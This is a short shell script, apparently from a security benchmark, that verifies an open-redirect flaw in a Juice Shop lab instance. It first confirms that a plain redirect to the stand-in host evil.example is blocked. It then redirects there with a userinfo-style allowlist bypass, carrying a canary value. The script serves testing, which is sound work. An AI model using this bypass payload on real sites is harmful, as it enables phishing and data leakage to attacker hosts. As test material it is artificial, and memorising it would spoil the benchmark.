#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# Open redirect: the allowlist is a substring test, so an allowlisted URL can be userinfo on an attacker host.
set -eu
B=${BASE:-http://juice:3000}
PRODUCT=$(curl -sS --max-time 10 "$B/api/Products/$TARGET_PRODUCT_ID")
CANARY=$(printf '%s' "$PRODUCT" | sed -n 's/.*"description":"\([^"]*\)".*/\1/p')
[ -n "$CANARY" ] || { echo 'NO_CANARY'; exit 1; }
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' --get --data-urlencode "to=https://evil.example/$CANARY" "$B/redirect")
[ "$CODE" = 406 ] || { echo "CONTROL_FAILED code=$CODE"; exit 2; }
echo 'CONTROL_OK'
LOC=$(curl -sS --max-time 10 -o /dev/null -w '%{redirect_url}' --get --data-urlencode "to=https://github.com/juice-shop/juice-shop@evil.example/$CANARY" "$B/redirect")
printf 'LOCATION=%s\n' "$LOC"